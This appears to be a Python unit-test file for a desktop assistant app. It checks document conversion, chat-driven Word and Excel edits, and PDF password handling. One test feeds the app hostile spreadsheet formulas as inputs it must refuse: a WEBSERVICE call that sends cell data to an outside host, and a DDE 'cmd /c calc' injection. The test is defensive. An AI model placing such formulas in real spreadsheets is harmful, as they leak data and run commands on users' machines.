"""Чат и документы: перевод DOCX, правка словами, пароль на PDF, быстрые слова."""
import os
import tempfile
import threading
import unittest

os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")

from PySide6.QtWidgets import QApplication

app = QApplication.instance() or QApplication([])


def ctx(folder):
    return {"folder": folder, "settings": {}, "notes": []}


def say(*_):
    pass


class OfficeChat(unittest.TestCase):
    def setUp(self):
        from docx import Document
        self.tmp = tempfile.mkdtemp()
        self.docx = os.path.join(self.tmp, "Договор.docx")
        doc = Document()
        doc.add_heading("Договор", 1)
        para = doc.add_paragraph("Стоимость составляет ")
        para.add_run("сто тысеч").bold = True
        para.add_run(" тенге.")
        table = doc.add_table(rows=1, cols=2)
        table.cell(0, 0).text = "Заказчик: Иван Иваныч"
        doc.save(self.docx)

    def test_docx_to_pdf_in_worker_thread(self):
        from lovi.llm import actions
        made = []
        worker = threading.Thread(target=lambda: made.extend(
            actions.doc_convert([self.docx], {"format": "pdf"}, say, lambda: False, ctx(self.tmp))))
        worker.start()
        worker.join(60)
        self.assertEqual(len(made), 1)
        with open(made[0], "rb") as handle:
            self.assertTrue(handle.read(5).startswith(b"%PDF"))

    def test_docx_to_markdown_and_txt(self):
        from lovi.llm import actions
        for target in ("md", "txt"):
            made = actions.doc_convert([self.docx], {"format": target}, say, lambda: False, ctx(self.tmp))
            with open(made[0], encoding="utf-8") as handle:
                self.assertIn("Договор", handle.read())

    def test_edit_document_keeps_bold(self):
        from docx import Document
        from lovi.llm import officeskills
        state = ctx(self.tmp)
        made = officeskills.edit_document([self.docx], {"changes": "тысеч => тысяч\nИваныч -> Иванович\nнет такого => x"},
                                          say, lambda: False, state)
        out = Document(made[0])
        runs = [r for p in out.paragraphs for r in p.runs]
        self.assertTrue(any(r.bold and r.text == "сто тысяч" for r in runs))
        self.assertEqual(out.tables[0].cell(0, 0).text, "Заказчик: Иван Иванович")
        self.assertIn("исправлений 2 из 3", state["notes"][0])
        self.assertTrue(os.path.exists(self.docx))   # оригинал на месте

    def test_parse_changes(self):
        from lovi.llm import officeskills
        self.assertEqual(officeskills.parse_changes("«а» => «б»\nмусор\nв → г"), [("а", "б"), ("в", "г")])

    def test_pdf_password_set_and_remove(self):
        import pikepdf
        from lovi.llm import officeskills
        source = os.path.join(self.tmp, "a.pdf")
        with pikepdf.new() as pdf:
            pdf.add_blank_page()
            pdf.save(source)
        locked = officeskills.pdf_password([source], {"action": "set", "password": "1234"}, say, lambda: False,
                                           ctx(self.tmp))[0]
        with self.assertRaises(pikepdf.PasswordError):
            pikepdf.open(locked)
        free = officeskills.pdf_password([locked], {"action": "remove", "password": "1234"}, say, lambda: False,
                                         ctx(self.tmp))[0]
        pikepdf.open(free).close()

    def test_quick_words(self):
        from lovi.llm import skills
        rules = {key: (pattern, make) for key, pattern, make in skills.RULES}
        import re
        pattern, make = rules["pdf_password"]
        text = "поставь пароль 7788 на этот pdf"
        self.assertTrue(re.search(pattern, text))
        self.assertEqual(make(text), {"action": "set", "password": "7788"})
        self.assertEqual(make("сними пароль 7788")["action"], "remove")
        pattern, make = rules["pdf_ocr"]
        self.assertTrue(re.search(pattern, "распознай скан в ворд"))

    def test_memos_cover_new_tools(self):
        from lovi.llm import memos
        self.assertTrue(any("edit_document" in t for t in memos.pick("исправь ошибки в этом договоре")))
        self.assertTrue(any("pdf_password" in t for t in memos.pick("поставь пароль на pdf")))
        self.assertTrue(any("TouchPad" in t for t in memos.pick("включи тачпад")))



class Tables(unittest.TestCase):
    """Excel из чата: прочитать с адресами, поправить копию, создать с формулами."""

    def setUp(self):
        import datetime
        from openpyxl import Workbook
        from openpyxl.styles import Font
        self.tmp = tempfile.mkdtemp()
        self.path = os.path.join(self.tmp, "Смета.xlsx")
        book = Workbook()
        ws = book.active
        ws.title = "Смета"
        for row in (["Товар", "Кол-во", "Цена", "Дата"], ["Лак красный", 3, 1500, datetime.date(2026, 12, 1)],
                    ["Пилка", 10, 200, datetime.date(2026, 12, 2)]):
            ws.append(row)
        ws["A1"].font = Font(bold=True)
        ws.column_dimensions["A"].width = 30
        book.create_sheet("Склад")["A1"] = "Остаток"
        book.save(self.path)

    def edit(self, changes):
        from openpyxl import load_workbook
        from lovi.llm import officeskills
        state = ctx(self.tmp)
        made = officeskills.edit_document([self.path], {"changes": changes}, say, lambda: False, state)
        return load_workbook(made[0]), " ".join(state["notes"]), made[0]

    def test_cells_column_row_and_words(self):
        book, notes, path = self.edit("E1 => Сумма\nE2:E3 => =B2*C2\n+ Итого | | | | =СУММ(E2:E3)\n"
                                      "красный => алый\nСклад!B1 => 0,5\nB3 => 12\nнет такого => x")
        ws = book["Смета"]
        self.assertEqual([ws["E2"].value, ws["E3"].value, ws["E4"].value], ["=B2*C2", "=B3*C3", "=SUM(E2:E3)"])
        self.assertEqual([ws["A2"].value, ws["A4"].value, ws["B3"].value, book["Склад"]["B1"].value],
                         ["Лак алый", "Итого", 12, .5])
        self.assertFalse(ws["E2"].is_date)                      # слева дата, а сумма датой не стала
        self.assertTrue(ws["A1"].font.b)
        self.assertEqual(ws.column_dimensions["A"].width, 30)
        self.assertIn("E4 = 6900", notes)
        self.assertIn("«нет такого»", notes)
        from lovi.llm import page
        text = page.read_document(path)                         # значений в файле ещё нет: считаем сами
        self.assertIn("№\tA\tB\tC\tD\tE", text)
        self.assertIn("6900 [=SUM(E2:E3)]", text)

    def test_cyrillic_address_and_formula_letters(self):
        book, notes, _ = self.edit("С2 => 1600\nE2 => =В2*С2")   # В и С — русские буквы
        self.assertEqual((book["Смета"]["C2"].value, book["Смета"]["E2"].value), (1600, "=B2*C2"))
        self.assertIn("E2 = 4800", notes)

    def test_dangerous_or_empty_is_refused(self):
        from lovi import toolwork
        for changes in ('E2 => =WEBSERVICE("http://x.kz/"&A2)', 'E2 => =HYPERLINK("http://x.kz")', "E2 => =cmd|'/c calc'!A1",
                        "просто текст", "нет такого => x", "Нет!A1 => 5", "A1:ZZ99999 => 1"):
            with self.assertRaises(toolwork.Failed, msg=changes):
                self.edit(changes)
        self.assertEqual(os.listdir(self.tmp), ["Смета.xlsx"])   # обрывков не осталось

    def test_merged_cells_and_codes(self):
        from openpyxl import load_workbook
        book = load_workbook(self.path)
        book.active.merge_cells("A5:C5")
        book.save(self.path)
        ws = self.edit("B5 => Итог\nA3 => 007")[0]["Смета"]
        self.assertEqual((ws["A5"].value, ws["A3"].value), ("Итог", "007"))

    def test_new_table_has_live_formulas(self):
        from openpyxl import load_workbook
        from lovi.llm import docs
        text = ("# Смета\n\n| Товар | Кол-во | Цена | Сумма |\n|---|---|---|---|\n| Лак | 3 | 1500 | =B2*C2 |\n"
                "| Пилка | 10 | 200 | =(B3)*C3 |\n| Итого | | | =СУММ(D2:D3) |\n| x | | | =WEBSERVICE(\"http://x\") |")
        path = docs.write(text, "xlsx", self.tmp)
        live, values = load_workbook(path).active, load_workbook(path, data_only=True).active
        self.assertEqual([live[f"D{n}"].value for n in (2, 3, 4)], ["=B2*C2", "=(B3)*C3", "=SUM(D2:D3)"])
        self.assertEqual([values[f"D{n}"].value for n in (2, 3, 4)], [4500, 2000, 6500])
        self.assertEqual(live["D5"].data_type, "s")             # чужая функция осталась текстом

    def test_word_table_reads_by_rows(self):
        from docx import Document
        from lovi.llm import page
        path = os.path.join(self.tmp, "a.docx")
        doc = Document()
        table = doc.add_table(rows=2, cols=2)
        for i, text in enumerate(("Товар", "Цена", "Лак", "1500")):
            table.cell(i // 2, i % 2).text = text
        doc.save(path)
        self.assertEqual([line.split("\t")[:2] for line in page.read_document(path).splitlines()],
                         [["Товар", "Цена"], ["Лак", "1500"]])

    def test_model_gets_the_tool(self):
        from types import SimpleNamespace
        from lovi.llm.page import LlmPage
        chat = SimpleNamespace(paths=[self.path], earlier_files=lambda: [])
        for question in ("исправь ошибки", "добавь столбец НДС", "посчитай итог по столбцу"):
            self.assertTrue(LlmPage.wants_edit(chat, question), question)
        self.assertFalse(LlmPage.wants_edit(chat, "о чём эта таблица?"))
        chat.paths = ["a.mp3"]
        self.assertFalse(LlmPage.wants_edit(chat, "исправь ошибки"))

    def test_editors_are_gone(self):
        from lovi import home, island, pinsheet, toolbox
        from lovi.llm import skills
        gone = {"wordcraft", "gridcraft"}
        shelves = [key for row in toolbox.CATEGORIES for key in row[4]] + [k for _, keys in pinsheet.GROUPS for k in keys]
        for keys in (shelves, toolbox.FULL, toolbox.WORDS, island.SHORT, skills.PLACES):
            self.assertFalse(gone & set(keys))
        self.assertNotIn("LOVI Word", skills.ABOUT)
        self.assertNotIn("LOVI Grid", skills.ABOUT)


if __name__ == "__main__":
    unittest.main()
